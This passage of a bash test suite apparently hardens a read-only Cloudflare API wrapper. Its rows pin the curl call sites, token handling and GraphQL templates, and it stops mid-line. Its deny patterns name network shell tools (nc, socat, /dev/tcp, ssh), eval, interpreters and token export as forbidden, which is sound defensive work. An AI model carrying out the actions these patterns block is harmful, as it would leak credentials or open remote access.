# arith_ids: the identifiers inside every $(( ... )) and for (( ... )) construct, with parentheses balanced (a nested ( ) is kept).
arith_ids() {
  awk '{ s = $0; while ((p = match(s, /[$][(][(]|for [(][(]/)) > 0) { s = substr(s, p + RLENGTH); d = 2; o = ""
    while (length(s) > 0) { c = substr(s, 1, 1); s = substr(s, 2); if (c == "(") d++; else if (c == ")") { d--; if (d == 0) break }; o = o c }
    print o } }' "$1" | grep -oE '[A-Za-z_][A-Za-z0-9_]*' | sort -u | tr '\n' ' '
}
# default_forms: every ${NAME-, ${NAME:-, ${NAME=, ${NAME?, ${NAME+ (colon optional, ! indirection included)
default_forms() { grep -oE '[$][{]!?[A-Za-z_0-9]+:?[-=?+]' "$1" | sort -u | tr '\n' ' '; }
# fn_body <name> <file>: the whole function, from its `name() {` line to the first column-0 `}`
fn_body() { sed -n "/^$1() {/,/^}/p" "$2"; }
# code_only <file>: the shell code with every quoted text emptied (the quote marks stay) and every comment dropped. A small quote
# scanner, state carried across lines: '...', $'...' (backslash escapes), "..." (backslash escapes; a $( inside returns to code
# until its parentheses balance), and a # that starts a word. It exists for the ban rows below (`source` / `.` as a command, `~`),
# so a jq program or a message that holds those characters is not code.
code_only() {
  awk '
    function push(s, d) { sp++; st[sp] = s; dp[sp] = d }
    BEGIN { sp = 0; push("c", -1) }
    {
      line = $0; n = length(line); out = ""; i = 1
      while (i <= n) {
        ch = substr(line, i, 1); nx = substr(line, i + 1, 1); s = st[sp]
        if (s == "s") { if (ch == "\047") { out = out ch; sp-- } i++; continue }
        if (s == "a") { if (ch == "\\") { i += 2; continue } if (ch == "\047") { out = out ch; sp-- } i++; continue }
        if (s == "d") {
          if (ch == "\\") { i += 2; continue }
          if (ch == "\"") { out = out ch; sp--; i++; continue }
          if (ch == "$" && nx == "(") { out = out "$("; push("c", 1); i += 2; continue }
          i++; continue
        }
        if (ch == "\\") { out = out ch nx; i += 2; continue }
        if (ch == "#" && (i == 1 || substr(line, i - 1, 1) ~ /[[:space:]]/)) break
        if (ch == "$" && nx == "\047") { out = out "$\047"; push("a", -1); i += 2; continue }
        if (ch == "\047") { out = out ch; push("s", -1); i++; continue }
        if (ch == "\"") { out = out ch; push("d", -1); i++; continue }
        if (dp[sp] > 0 && ch == "(") dp[sp]++
        if (dp[sp] > 0 && ch == ")") { dp[sp]--; if (dp[sp] == 0) { out = out ch; sp--; i++; continue } }
        out = out ch; i++
      }
      print out
    }' "$1"
}
# the two ban patterns, applied to code_only output: `source` or `.` as a command word, and a `~` that is not the [[ =~ ]] operator
# (an assignment `x=~user` IS a tilde expansion, so `NAME=~` is flagged; the operator is written ` =~ ` with a space before it)
SOURCE_BAN_RE='(^|[;&|({!]|[[:space:]])(source|\.)[[:space:]]+[^[:space:]]'
TILDE_BAN_RE='(^|[^=])~|[A-Za-z0-9_]=~'
# redir_bad <file>: the code lines (code_only output) that hold an input redirection reading a FILE. Every `<` in the wrapper's code
# today is `< <(` (9 of them: stdin from a process substitution, whose contents are code that the other censuses read) or a `<=`
# inside `for (( ))`. Decided per form, in order: (( )) regions (with $(( and for ((, parentheses balanced) are dropped, as their
# < and <= compare; `<<` and `<<<` are dropped, as heredocs and here-strings carry literal text and have their own refusing row
# ("no here-string or heredoc"); `< <(` and a bare `<(` (a process substitution passed as an argument) are dropped. Any `<` left is
# a read from a path: `< /path`, `<"$f"`, `$(< f)`, `0< f`, `<> f`, and a `<` string test inside [[ ]] (not used; refused too).
redir_bad() {
  code_only "$1" | awk '{
      s = $0; o = ""
      while ((p = index(s, "((")) > 0) {
        o = o substr(s, 1, p - 1); s = substr(s, p + 2); d = 2
        while (length(s) > 0) { c = substr(s, 1, 1); s = substr(s, 2); if (c == "(") d++; else if (c == ")") { d--; if (d == 0) break } }
      }
      print o s
    }' | sed -E 's/<<<?//g; s/<[[:space:]]+<[(]//g; s/<[(]//g' | grep -n '<' || true
}

grp_source() {
  t "source: wrapper file is non-empty after comment stripping (anchor for every lacks-row)" test -s "$STRIPPED"
  t "source: sandbox rewrite of CURL= matches exactly once" test "$SANDBOX_OK" = 1
  t "source: literal CURL=/usr/bin/curl is present" grep -qx 'CURL=/usr/bin/curl' "$STRIPPED"
  t "source: no environment override of the curl path (no CURL=\${...})" bash -c '! grep -Eq "^CURL=.*[$]" "$1"' _ "$STRIPPED"
  t "source: anchor - set -uo pipefail is present" src_has '^set -uo pipefail'
  tn "source: no set -x / xtrace enabling" src_has '(^|[;[:space:]])set[[:space:]]+-[A-Za-z]*x|xtrace'
  t "source: anchor - xtrace refusal case present" src_has 'case "\$-" in'
  tn "source: no 2>/dev/null" src_has '2>[[:space:]]*/dev/null'
  tn "source: no mktemp" src_has 'mktemp'
  tn "source: no eval" src_has '(^|[^[:alnum:]_])eval([^[:alnum:]_]|$)'
  tn "source: no here-string or heredoc (<<)" src_has '<<'
  t "source: exactly two curl call sites (cf_get and cf_graphql)" eq "$(count_sites "$STRIPPED")" 2
  t "source: every curl call site starts /usr/bin/env -i \"\$CURL\" --disable" eq "$(curl_noenv_sites "$STRIPPED")" 0
  t "source: exactly one POST curl site and one GET curl site" eq "$(grep -F -- '"$CURL"' "$STRIPPED" | grep -c -e '-X POST')/$(grep -F -- '"$CURL"' "$STRIPPED" | grep -c -e '-X GET')" "1/1"
  t "source: exactly $NGQL cf_graphql callers (one per analytics subcommand)" eq "$(cf_graphql_sites "$STRIPPED")" "$NGQL"
  t "source: the GraphQL URL is the script constant \$BASE/graphql" eq "$(grep -cx 'GQL_URL="\$BASE/graphql"' "$STRIPPED")" 1
  tn "source: no bare curl command (curl by name)" src_has '^[[:space:]]*(/usr/bin/env -i )?curl[[:space:]]'
  assert_fixture_dir "$WORK"
  grep -F -- '"$CURL"' "$STRIPPED" > "$WORK/curl_lines.txt" || true
  t "source: anchor - the curl invocation line was extracted" test -s "$WORK/curl_lines.txt"
  tn "source: no -L / --location / -d / --data / --json / -T / -F flag on the curl line" grep -Eq '(^|[[:space:]])(-L|--location|-d|--data[a-z-]*|--json|-T|-F)([[:space:]]|$)' "$WORK/curl_lines.txt"
  t "source: anchor - -X GET present" src_has '-X GET'
  t "source: anchor - -X POST present" src_has '-X POST'
  t "source: anchor - --disable present" src_has -- '--disable'
  t "source: anchor - env -i curl invocation" src_has '/usr/bin/env -i "\$CURL" --disable'
  t "source: shebang is #!/usr/bin/env bash" eq "$(head -n 1 "$SUT_SRC")" '#!/usr/bin/env bash'
  if [[ "$SUT_SRC" == "$PROD" ]]; then
    t "source: production file is executable (test -x)" test -x "$PROD"
  fi
  t "source: header documents direct-exec invocation" has_file "$SUT_SRC" 'doppler run -p soleur -c prd_terraform -- plugins/soleur/scripts/cloudflare-readonly.sh'
  tn "source: header never shows doppler run ... -- bash" grep -Eq -- '--[[:space:]]+bash' "$SUT_SRC"
  # drift pin (#10479, Ref #10205): the header's dated snapshot of the config-settings ruleset must equal the counts in the
  # Terraform file, so a rule added to seo-config-rules.tf without a header update fails here instead of misleading a flip go.
  local TF="$REPO_ROOT/apps/web-platform/infra/seo-config-rules.tf" TF_RULES TF_SSL TF_ADOPTED_SSL
  TF_RULES="$(grep -cE '^[[:space:]]+rules \{' "$TF" || true)"
  # Since the ADR-321 item 13 cleanup (#10479) the two ORIGIN-TLS rules and their Doppler switches are gone and every rule in the
  # file is enabled, so enabled_ssl_rules is every `ssl = "..."` line (no exclusion). The adopted rule's ssl value is DERIVED from
  # the .tf (the rules block carrying ref dcb85b75...), never a fixed string: a reviewed rollback to `flexible` then edits only the
  # wrapper header's `with ssl=<value>`, and a header that disagrees with the .tf fails here. Guard 1 itself (the adopted rule is
  # the only app-host ssl rule, and it is strict) lives in apps/web-platform/test/seo-config-rules.test.ts.
  TF_SSL="$(grep -cE '^[[:space:]]+ssl[[:space:]]+=[[:space:]]+"' "$TF" || true)"
  TF_ADOPTED_SSL="$(awk '
    /^[[:space:]]*#/ { next }
    /^[[:space:]]+rules \{/ { inr = 1; ref = 0; ssl = "" }
    inr && /^[[:space:]]+ref[[:space:]]+=[[:space:]]+"dcb85b75bc3c4f4aa2a8c13a080bf854"/ { ref = 1 }
    inr && /^[[:space:]]+ssl[[:space:]]+=[[:space:]]+"/ { v = $0; sub(/^[^"]*"/, "", v); sub(/".*$/, "", v); ssl = v }
    inr && /^  \}/ { if (ref && ssl != "") print ssl; inr = 0 }
  ' "$TF")"
  t "snapshot: anchor - the Terraform file yields a non-zero rule count" test "${TF_RULES:-0}" -gt 0
  t "snapshot: anchor - the adopted rule's ssl value is derived from the .tf (${TF_ADOPTED_SSL:-<none>})" test -n "$TF_ADOPTED_SSL"
  t "snapshot: header enabled_ssl_rules equals the ssl rules in seo-config-rules.tf ($TF_SSL)" has_file "$SUT_SRC" "enabled_ssl_rules is $TF_SSL AND one of those rules has ref"
  t "snapshot: header states the adopted rule's ssl value from seo-config-rules.tf (with ssl=${TF_ADOPTED_SSL:-<none>})" has_file "$SUT_SRC" "ref dcb85b75bc3c4f4aa2a8c13a080bf854 with ssl=${TF_ADOPTED_SSL:-<none>} "
  t "snapshot: header rule_count equals the rules in seo-config-rules.tf ($TF_RULES)" has_file "$SUT_SRC" "AND rule_count is $TF_RULES; anything else"
  tn "snapshot: header no longer states the stale enabled_ssl_rules is 1" has_file "$SUT_SRC" 'enabled_ssl_rules is 1 AND'
  # census controls: the scan is live
  assert_fixture_dir "$WORK"
  printf '%s\n' 'x=$("$CURL" a)' 'y=$("$CURL" b)' > "$WORK/c2.txt"
  printf '%s\n' 'command -v curl >/dev/null' 'echo "curl exit"' > "$WORK/c0.txt"
  printf '%s\n' 'x=$(/usr/bin/env -i "$CURL" a)' > "$WORK/c1.txt"
  printf '%s\n' 'x=$(/usr/bin/env -i "$CURL" --disable a)' 'y=$("$CURL" --disable b)' > "$WORK/c3.txt"
  t "source control: the env -i census counts a bare curl site" eq "$(curl_noenv_sites "$WORK/c3.txt")" 1
  t "source control: a 2-site fixture counts 2" eq "$(count_sites "$WORK/c2.txt")" 2
  t "source control: a command -v fixture counts 0" eq "$(count_sites "$WORK/c0.txt")" 0
  t "source control: a 1-site fixture counts 1" eq "$(count_sites "$WORK/c1.txt")" 1
  # parity: array == case labels == --list output; non-empty and the length of the expected-name list
  local -a arr=() lab=() lst=()
  mapfile -t arr < <(array_names "$STRIPPED")
  mapfile -t lab < <(case_labels "$STRIPPED")
  run -- --list
  mapfile -t lst <<<"$OUT"
  t "parity: SUBCOMMANDS array is non-empty with length ${#ALLSUBS[@]}" eq "${#arr[@]}" "${#ALLSUBS[@]}"
  t "parity: dispatcher case labels are non-empty with length ${#ALLSUBS[@]}" eq "${#lab[@]}" "${#ALLSUBS[@]}"
  t "parity: --list output has length ${#ALLSUBS[@]}" eq "${#lst[@]}" "${#ALLSUBS[@]}"
  t "parity: array == case labels == --list (set equality)" eq "$(sorted_join "${arr[@]}")|$(sorted_join "${lab[@]}")" "$(sorted_join "${lst[@]}")|$(sorted_join "${arr[@]}")"
  t "parity: array equals the ${#ALLSUBS[@]} expected names" eq "$(sorted_join "${arr[@]}")" "$(sorted_join "${ALLSUBS[@]}")"
  t "list: --list exits 0" eq "$RC" 0
  t "list: --list names no Doppler project/config and calls no curl" bash -c '! grep -Eqi "doppler|prd" "$1"' _ "$WORK/comb.txt"
  t "list: --list never invoked curl" eq "$(ncalls)" 0

  # --- censuses: the request set, the curl binding, the child environments (each paired with a control fixture) ---
  assert_fixture_dir "$WORK"
  t "census: dispatcher arm terminators == $NARMS (one arm per subcommand plus the refusing default)" eq "$(case_arm_count "$STRIPPED")" "$NARMS"
  printf '%s\n' 'case "$SUB" in' "   \"raw\"|'purge') x ;;" $'\tzap) y ;;' '  *) z ;;' 'esac' > "$WORK/cl.txt"
  t "census control: the tolerant label extractor sees tab, 3-space, quoted and alternation arms" eq "$(case_labels "$WORK/cl.txt" | sort | tr '\n' ' ')" "purge raw zap "
  t "census control: the arm counter sees every terminator" eq "$(case_arm_count "$WORK/cl.txt")" 3
  t "census: exactly five cf_get call sites outside the function" eq "$(cf_get_sites "$STRIPPED")" 5
  local want_tpl vp
  want_tpl=$(printf '%s\n' \
    '"$BASE/accounts/$CF_ACCOUNT_ID/cfd_tunnel/$CF_TUNNEL_ID/connections"' \
    '"$BASE/accounts/$CF_ACCOUNT_ID/logs/audit?since=$since&before=$now&limit=$LIMIT&direction=desc"' \
    '"$BASE/zones/$CF_ZONE_ID/pagerules?status=active"' \
    '"$BASE/zones/$CF_ZONE_ID/rulesets/phases/http_config_settings/entrypoint"' \
    '"$BASE/zones/$CF_ZONE_ID/settings/ssl"' | sort | tr '\n' ' ')
  t "census: the five cf_get URL templates are exactly the fixed five" eq "$(cf_get_args "$STRIPPED" | tr '\n' ' ')" "$want_tpl"
  printf '%s\n' 'cf_get() { x; }' '  cf_get "a"' 'y; cf_get "b"' > "$WORK/g2.txt"
  t "census control: the function definition is not a call site; two calls count 2" eq "$(cf_get_sites "$WORK/g2.txt")" 2
  t "census: CURL is assigned exactly once" eq "$(curl_assigns "$STRIPPED")" 1
  t "census: that one assignment is the column-0 literal" eq "$(grep -cx 'CURL=/usr/bin/curl' "$STRIPPED")" 1
  tn "census: CURL is never exported, declared, read into or printf -v'd" src_has '(export|declare|typeset|readonly|local)[[:space:]]+(-[A-Za-z]+[[:space:]]+)?CURL|printf[[:space:]]+-v[[:space:]]+CURL|read[^;]*[[:space:]]CURL'
  printf '%s\n' '  [ -n "${X:-}" ] && CURL=$X' > "$WORK/cu1.txt"
  printf '%s\n' 'export CURL=/x' > "$WORK/cu2.txt"
  t "census control: an indented conditional override counts 1" eq "$(curl_assigns "$WORK/cu1.txt")" 1
  t "census control: an exported form counts 1" eq "$(curl_assigns "$WORK/cu2.txt")" 1
  strip_trailing "$STRIPPED" > "$WORK/nocomment.sh"
  t "census: anchor - the comment-free source still contains jq/date invocations" test -s "$WORK/nocomment.sh"
  t "census: jq and date are used in exactly 10 places (jq five times, date five times)" eq "$(tool_uses "$WORK/nocomment.sh")" 10
  t "census: every jq/date use is the exact call form \$(/usr/bin/env -i /usr/bin/<tool> ... (a trailing comment does not count)" eq "$(tool_anchored "$WORK/nocomment.sh")" "$(tool_uses "$WORK/nocomment.sh")"
  tn "census: no bare jq or date command" src_has '(^|[^[:alnum:]_/.-])(jq|date)[[:space:]]+-'
  t "census: no tool path built from a variable" eq "$(varpath_hits "$WORK/nocomment.sh")" 0
  printf '%s\n' 'x=$(/usr/bin/jq -c a) # $(/usr/bin/env -i /usr/bin/jq -c' > "$WORK/tw1.txt"
  strip_trailing "$WORK/tw1.txt" > "$WORK/tw1s.txt"
  printf '%s\n' 'x=$(/usr/bin/env -i /usr/bin/jq -c a) # trailing comment' '[ -x /usr/bin/jq ] || exit 1' 'y="${z##*/}" "$#"' > "$WORK/tw0.txt"
  strip_trailing "$WORK/tw0.txt" > "$WORK/tw0s.txt"
  t "census control: a decoy trailing comment is stripped, leaving 1 use and 0 anchored calls" eq "$(tool_uses "$WORK/tw1s.txt")/$(tool_anchored "$WORK/tw1s.txt")" "1/0"
  t "census control: a wrapped call survives the strip; the -x preflight is not a use" eq "$(tool_uses "$WORK/tw0s.txt")/$(tool_anchored "$WORK/tw0s.txt")" "1/1"
  t "census control: the strip leaves \$# and \${x##y} intact" has_file "$WORK/tw0s.txt" 'y="${z##*/}" "$#"'
  for vp in 'P=/usr/bin' 'x=$(/usr/bin/env -i $P/jq -r a)' 'x=$(/usr/bin/env -i "${P}"/date -u)' 'x=$(/usr/bin/env -i ${D:-/usr/bin}/date -u)' 'J=/opt/x/jq' 'local D=/usr/bin/date'; do
    printf '%s\n' "$vp" > "$WORK/vp.txt"
    t "census control: the variable-path ban flags: $vp" eq "$(varpath_hits "$WORK/vp.txt")" 1
  done
  printf '%s\n' 'PATH=/usr/bin:/bin' 'u="$BASE/zones/$CF_ZONE_ID/settings/ssl"' '[ -x /usr/bin/jq ] || exit 1' > "$WORK/vp.txt"
  t "census control: PATH=/usr/bin:/bin, URL templates and the -x preflight are not flagged" eq "$(varpath_hits "$WORK/vp.txt")" 0
  tn "census: no token, zone, account or tunnel variable on any jq/date line" bash -c '[ "$(grep -E "/usr/bin/(jq|date)" "$1" | grep -Ec "TOK|CF_API|CF_ZONE|CF_ACCOUNT|CF_TUNNEL|[$][{]?[!]")" -gt 0 ]' _ "$STRIPPED"
  printf '%s\n' 'x=$(/usr/bin/env -i /usr/bin/jq -c --arg t "$TOK" a)' > "$WORK/tk1.txt"
  tn "census control: a token variable on a jq line is detected" bash -c '[ "$(grep -E "/usr/bin/(jq|date)" "$1" | grep -Ec "TOK|CF_API|CF_ZONE|CF_ACCOUNT|CF_TUNNEL|[$][{]?[!]")" -eq 0 ]' _ "$WORK/tk1.txt"
  tn "source: no export of the token" src_has '(^|[;[:space:]])(export|declare[[:space:]]+-[A-Za-z]*x)[[:space:]]+(-[A-Za-z]+[[:space:]]+)?TOK'
  tn "source: no /dev/shm" src_has '/dev/shm'
  tn "source: no tee" src_has '(^|[^[:alnum:]_-])tee([^[:alnum:]_-]|$)'
  tn "source: no exec file-descriptor redirection" src_has '(^|[;[:space:]])exec[[:space:]]+[0-9]*[<>]'
  tn "source: no jq --arg / --args / --rawfile / --slurpfile / --jsonargs" src_has '[[:space:]]--(arg|args|rawfile|slurpfile|jsonargs)([[:space:]]|$)'
  tn "source: no NAME=value prefix on an env child" src_has '/usr/bin/env[[:space:]]+([A-Z_]+=|-[A-Za-z]*[[:space:]]+[A-Z_]+=)'
  t "source: the xtrace refusal list names exactly the dispatcher TOKVAR names plus CF_API_TOKEN" eq "$(xtrace_names "$STRIPPED" | tr '\n' ' ')" "$({ tokvar_names "$STRIPPED"; echo CF_API_TOKEN; } | sort -u | tr '\n' ' ')"
  t "source: anchor - the dispatcher binds exactly six token variables" eq "$(tokvar_names "$STRIPPED" | wc -l)" 6
  t "source: the analytics token is bound only by the $NGQL analytics arms" eq "$(dispatcher_block "$STRIPPED" | grep -c 'TOKVAR=CF_API_TOKEN_ANALYTICS_READ')/$(dispatcher_block "$STRIPPED" | grep -E '^[[:space:]]*analytics-[a-z-]+\)' | grep -c 'TOKVAR=CF_API_TOKEN_ANALYTICS_READ')" "$NGQL/$NGQL"
  # the compiled-in query templates: read-only by construction (a static check; there is no runtime keyword gate)
  grep -E '^GQL_(HEALTH|EDGE|COLO)_TPL=' "$STRIPPED" > "$WORK/tpl_lines.txt" || true
  t "source: anchor - exactly $NGQL query template constants" eq "$(wc -l < "$WORK/tpl_lines.txt")" "$NGQL"
  tn "source: neither template constant holds mutation, subscription or __schema" grep -Eqi 'mutation|subscription|__schema' "$WORK/tpl_lines.txt"
  t "source: query 2 orders datetimeHour_DESC and queries 1 and 3 datetimeHour_ASC" eq "$(grep -c 'datetimeHour_DESC' "$WORK/tpl_lines.txt")/$(grep -c 'datetimeHour_ASC' "$WORK/tpl_lines.txt")" "1/2"
  t "source: the per-query limit travels through its own --argjson name" src_has 'argjson qlimit "\$QLIMIT"'
  t "source: LIMIT is assigned once as 50" eq "$(grep -cE '^LIMIT=50$' "$STRIPPED")" 1
  t "source: the literal 50 appears exactly once (the LIMIT assignment)" eq "$(grep -cw '50' "$STRIPPED")" 1
  t "source: the truncated test reads the same LIMIT via --argjson" src_has 'argjson limit "\$LIMIT"'
  t "source: the audit URL template uses \$LIMIT" src_has 'limit=\$LIMIT&direction=desc'

  # --- structural pins from the #12515 review: every edge into the two curl sites is pinned by full-line equality, not by a name ---
  t "source control: eq accepts equal strings" eq a a
  tn "source control: eq rejects a mismatch" eq a b
  t "source: BASE is assigned once, as the exact api.cloudflare.com literal" eq "$(grep -cx "BASE='https://api.cloudflare.com/client/v4'" "$STRIPPED")/$(grep -cE '^[[:space:]]*(export[[:space:]]+)?BASE=' "$STRIPPED")" "1/1"
  t "source: Q11.R3 the only \${NAME-default} style expansions (colon optional, any of - = ? +) are the sixteen known ones" eq "$(default_forms "$STRIPPED")" "$(sorted_join '${!TOKVAR:-' '${CF_RO_ENV_CLOSED:-' '${1:-' '${2:-' '${CF_ACCOUNT_ID:-' '${CF_TUNNEL_ID:-' '${CF_ZONE_ID:-' '${DOPPLER_CONFIG:-' '${DOPPLER_PROJECT:-' '${CF_API_TOKEN:+' '${CF_API_TOKEN_ANALYTICS_READ:+' '${CF_API_TOKEN_AUDIT:+' '${CF_API_TOKEN_PAGERULES_READ:+' '${CF_API_TOKEN_RULESETS:+' '${CF_API_TOKEN_TUNNEL_READ:+' '${CF_API_TOKEN_ZONE_SETTINGS:+')"
  t "source: TOK is read by one exact line and assigned in exactly three places (init, read, trim)" eq "$(grep -cxF '  TOK="${!TOKVAR:-}"' "$STRIPPED")/$(grep -cE '(^|[[:space:]])TOK=' "$STRIPPED")" "1/3"
  t "source: the CF_* names the code reads are exactly the six tokens, CF_API_TOKEN (xtrace test), CF_ZONE_ID, CF_ACCOUNT_ID, CF_TUNNEL_ID and the closed-environment guard CF_RO_ENV_CLOSED" eq "$(grep -oE 'CF_[A-Z0-9_]+' "$STRIPPED" | sort -u | tr '\n' ' ')" "CF_ACCOUNT_ID CF_API_TOKEN CF_API_TOKEN_ANALYTICS_READ CF_API_TOKEN_AUDIT CF_API_TOKEN_PAGERULES_READ CF_API_TOKEN_RULESETS CF_API_TOKEN_TUNNEL_READ CF_API_TOKEN_ZONE_SETTINGS CF_RO_ENV_CLOSED CF_TUNNEL_ID CF_ZONE_ID "
  t "source: each curl line carries exactly four dollar signs before its stdin feed (the out=\$( capture, \$CURL, the -w format, the URL variable), so no expansion extends the argv" eq "$(dollars_before_stdin "$WORK/curl_lines.txt")" "4 4 "
  printf '%s\n' 'x=$(/usr/bin/env -i "$CURL" --disable --noproxy "*" -X GET "${CF_CURL_EXTRA:-}" -w $'"'"'\n%{http_code}'"'"' --config - "$url" < <(a))' > "$WORK/dl1.txt"
  t "source control: an expansion added to a curl line is counted" eq "$(dollars_before_stdin "$WORK/dl1.txt")" "5 "
  tn "source: no wget, /dev/tcp, /dev/udp, nc, ncat, socat, telnet, ssh or scp anywhere" src_has 'wget|/dev/(tcp|udp)|(^|[^[:alnum:]_-])(nc|ncat|socat|telnet|ssh|scp)([^[:alnum:]_-]|$)'
  t "source: the only absolute tool paths are curl, date, env and jq" eq "$(grep -oE '/(usr/)?bin/[a-z0-9_-]+' "$STRIPPED" | sort -u | tr '\n' ' ')" "/usr/bin/curl /usr/bin/date /usr/bin/env /usr/bin/jq "
  t "source: /usr/bin/curl appears once (the CURL= assignment)" eq "$(grep -c '/usr/bin/curl' "$STRIPPED")" 1
  t "source: \$CURL is used only in its two quoted call forms" eq "$(grep -oE '[$][{]?CURL' "$STRIPPED" | wc -l)/$(grep -oF '"$CURL"' "$STRIPPED" | wc -l)" "2/2"
  t "source: the body assignments and the cf_graphql calls of the analytics subcommands are the exact lines" eq "$(grep -cxF '  body=$(gql_fill "$GQL_HEALTH_TPL")' "$STRIPPED")/$(grep -cxF '  body=$(gql_fill "$GQL_EDGE_TPL")' "$STRIPPED")/$(grep -cxF '  body=$(gql_fill "$GQL_COLO_TPL")' "$STRIPPED")/$(grep -cxF '  cf_graphql "$body"' "$STRIPPED")" "1/1/1/$NGQL"
  t "source: body is assigned in exactly $((NGQL + 1)) places (the analytics subcommands and the function argument)" eq "$(grep -cE '(^|[[:space:]])body=' "$STRIPPED")" "$((NGQL + 1))"
  t "source: every constant whose name holds TPL is one of the $NGQL query templates" eq "$(grep -cE '^[A-Z_]*TPL[A-Z_]*=' "$STRIPPED")" "$NGQL"
  tn "source: mutation, subscription or __schema appears nowhere in the code (comments stripped)" src_has 'mutation|subscription|__schema'
  t "source: each analytics subcommand body holds exactly one cf_graphql call" eq "$(sub_calls sub_analytics_health)/$(sub_calls sub_analytics_edge_errors)/$(sub_calls sub_analytics_health_colo)" "1/1/1"
  # every edge into the curl sites and the body is pinned by whole-line equality (each line must occur exactly once)
  local pl pin_bad=""
  while IFS= read -r pl; do
    [[ "$(grep -cxF -- "$pl" "$STRIPPED")" == 1 ]] || pin_bad+=" [${pl:0:48}]"
  done <<'PINNED'
  out=$(/usr/bin/env -i "$CURL" --disable --noproxy '*' -X GET -sS --max-time 20 --max-redirs 0 -w $'\n%{http_code}' --config - "$url" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOK") 2>&1)
  out=$(/usr/bin/env -i "$CURL" --disable --noproxy '*' -X POST -sS --max-time 20 --max-redirs 0 -w $'\n%{http_code}' --config - "$GQL_URL" < <(gql_stdin "$esc") 2>&1)
  TOK="${TOK%"${TOK##*[![:space:]]}"}"
  b="${b//@ZONE@/$CF_ZONE_ID}"
  b="${b//@START@/$WIN_START}"
  b="${b//@END@/$WIN_END}"
  printf '%s' "$b"
  esc="${body//\\/\\\\}"
  esc="${esc//\"/\\\"}"
  printf 'header = "Authorization: Bearer %s"\nheader = "Content-Type: application/json"\ndata-raw = "%s"\n' "$TOK" "$1"
    case "$res" in *$'\n'*) bad_shape ;; '{"'*'}') : ;; *) bad_shape ;; esac
    res="{$2,${res#\{}"
  project '.data.viewer.zones[0].httpRequestsAdaptiveGroups as $g | {subcommand: "analytics-health-colo", window_hours: $hours, rows: ($g | length), truncated: ($qlimit <= ($g | length)), note: "counts are sampled estimates (adaptive sampling); durations are origin response time per Cloudflare colo for the host app.soleur.ai and the path /health only, with no requestSource filter", series: ([$g[] | {hour: .dimensions.datetimeHour, colo: (.dimensions.coloCode | colo), count: .count, avg_ms: (.avg.originResponseDurationMs | r1), p50_ms: (.quantiles.originResponseDurationMsP50 | r1), p90_ms: (.quantiles.originResponseDurationMsP90 | r1)}] | sort_by([.hour, .colo]))}' "$(printf '"zone":"%s","window_end":"%s"' "$CF_ZONE_ID" "$WIN_END")"
PINNED
  t "source: the two curl lines, the token trim, the gql_fill substitutions, the two esc lines, the gql_stdin printf and the project prefix splice are each the exact line, once (not pinned:${pin_bad:- none})" eq "$pin_bad" ""
  tn "source: no backtick command substitution anywhere in the code" src_has '[`]'
  tn "source: no += append assignment anywhere in the code" src_has '[+]='
  tn "source: no interpreter, resolver or probe tool by name (python, perl, openssl, getent, dig, nslookup, ruby)" src_has '(^|[^[:alnum:]_-])(python3?|perl|openssl|getent|dig|nslookup|ruby)([^[:alnum:]_-]|$)'
  t "source: the header maps every other exit 11 and 14 reason to the leading reason token only" has_file "$SUT_SRC" 'every other exit 11 and 14 reason -> `other: <the'
  t "source: GQL_MSG_RE is the exact line and the only assignment" eq "$(grep -cxF "$MSG_RE_LINE" "$STRIPPED")/$(grep -c '^GQL_MSG_RE=' "$STRIPPED")" "1/1"
  t "source: export LC_ALL=C is the exact line, once (it is what keeps non-ASCII digits and letters out of the grammar)" eq "$(grep -cx 'export LC_ALL=C' "$STRIPPED")" 1
  t "source: MAX_HOURS does not exceed the health query's row limit (one row per hour)" test "$(sed -n 's/^MAX_HOURS=//p' "$STRIPPED")" -le "$(grep -E '^GQL_HEALTH_TPL=' "$STRIPPED" | grep -oE 'limit:[0-9]+' | head -n 1 | cut -d: -f2)"
  t "source: QLIMIT's value inside sub_analytics_edge_errors equals the edge query's limit (so truncated fires at the cap)" eq "$(fn_qlimit sub_analytics_edge_errors)" "$(tpl_limit GQL_EDGE_TPL)"
  t "source: QLIMIT's value inside sub_analytics_health_colo equals the colo query's limit (so truncated fires at the cap)" eq "$(fn_qlimit sub_analytics_health_colo)" "$(tpl_limit GQL_COLO_TPL)"
  # --- the per-colo read (#12846): the offset globals, the fail-closed bound and the one prefixed projection ---
  t "source: MAX_OFFSET and END_OFFSET are the exact unconditional global lines, once each" eq "$(grep -cx 'MAX_OFFSET=527' "$STRIPPED")/$(grep -cx 'END_OFFSET=0' "$STRIPPED")" "1/1"
  t "source: END_OFFSET is assigned in exactly two places (the global and need_colo_args)" eq "$(grep -cE '(^|[[:space:];])END_OFFSET=' "$STRIPPED")/$(grep -cxF '  END_OFFSET="$3"' "$STRIPPED")" "2/1"
  t "source: END_OFFSET enters arithmetic once, as the exact additive line after the window end" eq "$(grep -c 'END_OFFSET \*' "$STRIPPED")/$(grep -cxF '  end=$((end - END_OFFSET * 3600))' "$STRIPPED")" "1/1"
  t "source: the offset bound is the fail-closed -le form, once, and nothing tests the offset with -gt" eq "$(grep -cxF '  [ "$3" -le "$MAX_OFFSET" ] || die 64 "refused: end offset is above the maximum of $MAX_OFFSET"' "$STRIPPED")/$(grep -c '"$3" -gt' "$STRIPPED")" "1/0"
  t "source: exactly one project call passes a second argument (the analytics-health-colo arm)" eq "$(grep -cE "^[[:space:]]*project '[^']*' \"" "$STRIPPED")/$(grep -E "^[[:space:]]*project '[^']*' \"" "$STRIPPED" | grep -c 'subcommand: "analytics-health-colo"')" "1/1"
  t "source: the colo query filters the host and the path, groups by coloCode and has no requestSource filter" bash -c 'l=$(grep -E "^GQL_COLO_TPL=" "$1"); [[ "$l" == *"clientRequestHTTPHost:\\\"app.soleur.ai\\\",clientRequestPath:\\\"/health\\\""* && "$l" == *"dimensions{datetimeHour coloCode}"* && "$l" != *requestSource* ]]' _ "$STRIPPED"
  t "source: the header says an api-error parenthetical is never copied into a Records line" has_file "$SUT_SRC" "anything in parentheses is DATA and is never copied"
  # --- CTO ruling Q11: closed censuses over the comment-stripped wrapper. The expected sets are literals measured from the wrapper,
  # never derived from it at test time, so ANY added name, arithmetic operand or default-form expansion reds a row. ---
  t "source: Q11.R1 the names the code reads are exactly the known set (a new \$NAME or \${NAME read fails)" eq "$(name_set "$STRIPPED")" "$(sorted_join \
    b BASE BASH body BODY CF_ACCOUNT_ID CF_API_TOKEN CF_API_TOKEN_ANALYTICS_READ CF_API_TOKEN_AUDIT CF_API_TOKEN_PAGERULES_READ CF_API_TOKEN_RULESETS \
